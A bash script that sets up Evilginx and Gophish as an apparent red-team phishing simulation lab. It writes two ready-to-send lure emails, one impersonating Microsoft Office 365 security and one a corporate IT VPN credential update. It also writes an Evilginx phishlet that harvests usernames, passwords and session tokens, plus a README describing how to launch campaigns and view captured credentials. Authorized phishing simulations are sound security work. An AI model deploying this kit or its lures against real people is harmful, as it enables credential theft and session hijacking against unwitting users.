#!/bin/bash

# Phishing Simulation Setup Script
# Configures Evilginx and Gophish for phishing campaigns

set -e

# Configuration
INSTALL_DIR="/opt/phishing-tools"
GO_VERSION="1.21.3"
EVILGINX_VERSION="3.2.0"
GOPHISH_VERSION="0.12.1"

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Logging function
log() {
    echo -e "${BLUE}[$(date +'%Y-%m-%d %H:%M:%S')]${NC} $1"
}

error() {
    echo -e "${RED}[ERROR]${NC} $1" >&2
}

success() {
    echo -e "${GREEN}[SUCCESS]${NC} $1"
}

warning() {
    echo -e "${YELLOW}[WARNING]${NC} $1"
}

# Check if running as root
check_root() {
    if [[ $EUID -ne 0 ]]; then
        error "This script must be run as root"
        exit 1
    fi
}

# Update system packages
update_system() {
    log "Updating system packages..."
    apt update && apt upgrade -y
    apt install -y curl wget git build-essential software-properties-common
    success "System packages updated"
}

# Install Go
install_go() {
    log "Installing Go $GO_VERSION..."
    
    if command -v go &> /dev/null; then
        warning "Go is already installed"
        return
    fi
    
    cd /tmp
    wget "https://go.dev/dl/go$GO_VERSION.linux-amd64.tar.gz"
    tar -C /usr/local -xzf "go$GO_VERSION.linux-amd64.tar.gz"
    
    # Add Go to PATH
    echo 'export PATH=$PATH:/usr/local/go/bin' >> /etc/profile
    echo 'export PATH=$PATH:/usr/local/go/bin' >> /root/.bashrc
    export PATH=$PATH:/usr/local/go/bin
    
    success "Go installed successfully"
}

# Install Evilginx
install_evilginx() {
    log "Installing Evilginx..."
    
    cd $INSTALL_DIR
    git clone https://github.com/kgretzky/evilginx2.git evilginx
    cd evilginx
    
    # Install dependencies
    go mod tidy
    go build
    
    # Create configuration directory
    mkdir -p /etc/evilginx
    cp phishlets/*.yaml /etc/evilginx/ 2>/dev/null || true
    
    success "Evilginx installed"
}

# Install Gophish
install_gophish() {
    log "Installing Gophish..."
    
    cd $INSTALL_DIR
    wget "https://github.com/gophish/gophish/releases/download/v$GOPHISH_VERSION/gophish-v$GOPHISH_VERSION-linux-64bit.zip"
    unzip "gophish-v$GOPHISH_VERSION-linux-64bit.zip"
    chmod +x gophish
    
    # Create configuration
    cat > config.json << EOF
{
    "admin_server": {
        "listen_url": "0.0.0.0:3333",
        "use_tls": false,
        "cert_path": "gophish_admin.crt",
        "key_path": "gophish_admin.key"
    },
    "phish_server": {
        "listen_url": "0.0.0.0:8080",
        "use_tls": false,
        "cert_path": "example.crt",
        "key_path": "example.key"
    },
    "db_name": "gophish",
    "db_path": "gophish.db",
    "migrations_path": "./db/migrations/",
    "contact_address": "admin@lab.local",
    "logging": {
        "filename": "gophish.log"
    }
}
EOF
    
    success "Gophish installed"
}

# Configure SSL certificates
setup_ssl_certificates() {
    log "Setting up SSL certificates..."
    
    cd $INSTALL_DIR
    
    # Create self-signed certificate for Gophish admin
    openssl req -new -x509 -keyout gophish_admin.key -out gophish_admin.crt -days 365 -nodes \
        -subj "/C=US/ST=State/L=City/O=Organization/CN=admin.lab.local"
    
    # Create certificate for phishing sites
    openssl req -new -x509 -keyout example.key -out example.crt -days 365 -nodes \
        -subj "/C=US/ST=State/L=City/O=Organization/CN=login.lab.local"
    
    success "SSL certificates created"
}

# Create phishing templates
create_phishing_templates() {
    log "Creating phishing email templates..."
    
    mkdir -p $INSTALL_DIR/templates
    
    # Office 365 phishing template
    cat > $INSTALL_DIR/templates/office365_phish.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <title>Office 365 - Verify Your Account</title>
    <style>
        body { font-family: Arial, sans-serif; margin: 0; padding: 20px; background-color: #f4f4f4; }
        .container { max-width: 600px; margin: 0 auto; background-color: white; padding: 20px; border-radius: 5px; box-shadow: 0 2px 5px rgba(0,0,0,0.1); }
        .header { text-align: center; margin-bottom: 30px; }
        .logo { color: #0078d4; font-size: 24px; font-weight: bold; }
        .content { line-height: 1.6; }
        .button { display: inline-block; background-color: #0078d4; color: white; padding: 12px 24px; text-decoration: none; border-radius: 4px; margin: 20px 0; }
        .footer { margin-top: 30px; font-size: 12px; color: #666; text-align: center; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <div class="logo">Microsoft Office 365</div>
        </div>
        <div class="content">
            <h2>Account Verification Required</h2>
            <p>Dear {{.FirstName}},</p>
            <p>We've detected unusual activity on your Office 365 account. To maintain security, please verify your account by clicking the link below.</p>
            <p>This verification must be completed within 24 hours to avoid account suspension.</p>
            <p style="text-align: center;">
                <a href="{{.URL}}" class="button">Verify Account</a>
            </p>
            <p>If you didn't request this verification, please ignore this email or contact our support team.</p>
            <p>Best regards,<br>Microsoft Security Team</p>
        </div>
        <div class="footer">
            <p>This email was sent by Microsoft Corporation. Please do not reply to this email.</p>
        </div>
    </div>
</body>
</html>
EOF

    # VPN phishing template
    cat > $INSTALL_DIR/templates/vpn_phish.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <title>VPN Access Update Required</title>
    <style>
        body { font-family: Arial, sans-serif; margin: 0; padding: 20px; background-color: #f4f4f4; }
        .container { max-width: 600px; margin: 0 auto; background-color: white; padding: 20px; border-radius: 5px; box-shadow: 0 2px 5px rgba(0,0,0,0.1); }
        .header { text-align: center; margin-bottom: 30px; }
        .logo { color: #2c5aa0; font-size: 24px; font-weight: bold; }
        .content { line-height: 1.6; }
        .button { display: inline-block; background-color: #2c5aa0; color: white; padding: 12px 24px; text-decoration: none; border-radius: 4px; margin: 20px 0; }
        .footer { margin-top: 30px; font-size: 12px; color: #666; text-align: center; }
        .urgent { background-color: #fff3cd; border: 1px solid #ffeaa7; padding: 10px; border-radius: 4px; margin: 15px 0; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <div class="logo">Corporate VPN Portal</div>
        </div>
        <div class="content">
            <div class="urgent">
                <strong>URGENT:</strong> VPN Access Update Required
            </div>
            <h2>Security Update Required</h2>
            <p>Hello {{.FirstName}},</p>
            <p>Our IT security team has implemented new security measures for VPN access. All users must update their VPN credentials to maintain access.</p>
            <p>Please click the link below to update your VPN credentials:</p>
            <p style="text-align: center;">
                <a href="{{.URL}}" class="button">Update VPN Credentials</a>
            </p>
            <p><strong>Important:</strong> Failure to update your credentials within 48 hours will result in VPN access suspension.</p>
            <p>If you have any questions, please contact the IT helpdesk.</p>
            <p>Best regards,<br>IT Security Team</p>
        </div>
        <div class="footer">
            <p>This is an automated message from the IT Security Team.</p>
        </div>
    </div>
</body>
</html>
EOF

    success "Phishing templates created"
}

# Configure Evilginx phishlets
configure_evilginx_phishlets() {
    log "Configuring Evilginx phishlets..."
    
    # Create custom phishlet for lab scenarios
    cat > /etc/evilginx/lab_phishlet.yaml << 'EOF'
name: 'lab-phishlet'
min_ver: 4
proxy_hosts:
  - {phish_sub: 'login', orig_sub: 'login', domain: 'lab.local', session: true, is_landing: false}
  - {phish_sub: 'www', orig_sub: 'www', domain: 'lab.local', session: false, is_landing: true}
  - {phish_sub: 'mail', orig_sub: 'mail', domain: 'lab.local', session: false, is_landing: false}
sub_filters:
  - {hostname: 'www.lab.local', sub: 'login', domain: 'lab.local', search: 'login.lab.local', replace: 'login.lab.local', mimes: ['text/html']}
  - {hostname: 'www.lab.local', sub: 'mail', domain: 'lab.local', search: 'mail.lab.local', replace: 'mail.lab.local', mimes: ['text/html']}
auth_tokens:
  - domain: 'login.lab.local'
    keys: ['username', 'password', 'token', 'session_id']
landing_paths:
  - path: '/'
    hostname: 'www.lab.local'
credentials:
  - key: 'username'
    search: 'name="username"'
    type: 'input'
  - key: 'password'
    search: 'name="password"'
    type: 'input'
  - key: 'token'
    search: 'name="csrf_token"'
    type: 'input'
EOF

    success "Evilginx phishlets configured"
}

# Create startup scripts
create_startup_scripts() {
    log "Creating startup scripts..."
    
    # Evilginx startup script
    cat > /etc/systemd/system/evilginx.service << EOF
[Unit]
Description=Evilginx Phishing Framework
After=network.target

[Service]
Type=simple
User=root
WorkingDirectory=$INSTALL_DIR/evilginx
ExecStart=$INSTALL_DIR/evilginx/evilginx
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
EOF

    # Gophish startup script
    cat > /etc/systemd/system/gophish.service << EOF
[Unit]
Description=Gophish Phishing Framework
After=network.target

[Service]
Type=simple
User=root
WorkingDirectory=$INSTALL_DIR
ExecStart=$INSTALL_DIR/gophish
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
EOF

    # Reload systemd
    systemctl daemon-reload
    
    success "Startup scripts created"
}

# Create management scripts
create_management_scripts() {
    log "Creating management scripts..."
    
    # Evilginx management script
    cat > $INSTALL_DIR/evilginx-manager.sh << 'EOF'
#!/bin/bash

EVILGINX_DIR="/opt/phishing-tools/evilginx"
EVILGINX_CONFIG="/etc/evilginx"

case "$1" in
    start)
        echo "Starting Evilginx..."
        cd $EVILGINX_DIR
        ./evilginx &
        echo $! > /var/run/evilginx.pid
        ;;
    stop)
        echo "Stopping Evilginx..."
        kill $(cat /var/run/evilginx.pid) 2>/dev/null || true
        rm -f /var/run/evilginx.pid
        ;;
    restart)
        $0 stop
        sleep 2
        $0 start
        ;;
    status)
        if [ -f /var/run/evilginx.pid ]; then
            echo "Evilginx is running (PID: $(cat /var/run/evilginx.pid))"
        else
            echo "Evilginx is not running"
        fi
        ;;
    *)
        echo "Usage: $0 {start|stop|restart|status}"
        exit 1
        ;;
esac
EOF

    # Gophish management script
    cat > $INSTALL_DIR/gophish-manager.sh << 'EOF'
#!/bin/bash

GOPHISH_DIR="/opt/phishing-tools"

case "$1" in
    start)
        echo "Starting Gophish..."
        cd $GOPHISH_DIR
        ./gophish &
        echo $! > /var/run/gophish.pid
        ;;
    stop)
        echo "Stopping Gophish..."
        kill $(cat /var/run/gophish.pid) 2>/dev/null || true
        rm -f /var/run/gophish.pid
        ;;
    restart)
        $0 stop
        sleep 2
        $0 start
        ;;
    status)
        if [ -f /var/run/gophish.pid ]; then
            echo "Gophish is running (PID: $(cat /var/run/gophish.pid))"
        else
            echo "Gophish is not running"
        fi
        ;;
    *)
        echo "Usage: $0 {start|stop|restart|status}"
        exit 1
        ;;
esac
EOF

    chmod +x $INSTALL_DIR/*.sh
    
    success "Management scripts created"
}

# Create configuration documentation
create_documentation() {
    log "Creating configuration documentation..."
    
    cat > $INSTALL_DIR/README.md << 'EOF'
# Phishing Simulation Setup

## Overview
This setup includes Evilginx and Gophish for conducting phishing simulations in the red team lab environment.

## Tools Installed

### Evilginx
- **Purpose**: Advanced phishing framework with session hijacking
- **Location**: `/opt/phishing-tools/evilginx`
- **Configuration**: `/etc/evilginx/`
- **Management**: `./evilginx-manager.sh {start|stop|restart|status}`

### Gophish
- **Purpose**: Open-source phishing framework for email campaigns
- **Location**: `/opt/phishing-tools/`
- **Web Interface**: `http://localhost:3333`
- **Default Credentials**: `admin:gophish`
- **Management**: `./gophish-manager.sh {start|stop|restart|status}`

## Usage Examples

### Evilginx Commands
```bash
# Start Evilginx
./evilginx-manager.sh start

# Configure phishlet
cd /opt/phishing-tools/evilginx
./evilginx phishlets hostname lab_phishlet login.lab.local

# Start phishing session
./evilginx sessions start john.doe

# View captured credentials
./evilginx sessions list
```

### Gophish Web Interface
1. Navigate to `http://localhost:3333`
2. Login with default credentials
3. Create email templates using the provided templates
4. Set up landing pages
5. Configure sending profiles
6. Launch campaigns

## Security Considerations
- These tools are for authorized testing only
- Ensure proper network isolation
- Monitor all activities
- Document all testing activities

## Legal Notice
Only use these tools on systems you own or have explicit permission to test.
EOF

    success "Documentation created"
}

# Main setup function
main() {
    log "Starting phishing simulation setup..."
    
    check_root
    update_system
    install_go
    install_evilginx
    install_gophish
    setup_ssl_certificates
    create_phishing_templates
    configure_evilginx_phishlets
    create_startup_scripts
    create_management_scripts
    create_documentation
    
    success "Phishing simulation setup completed successfully!"
    log "Evilginx location: $INSTALL_DIR/evilginx"
    log "Gophish location: $INSTALL_DIR/"
    log "Management scripts: $INSTALL_DIR/*-manager.sh"
    log "Documentation: $INSTALL_DIR/README.md"
}

# Run main function
main "$@"
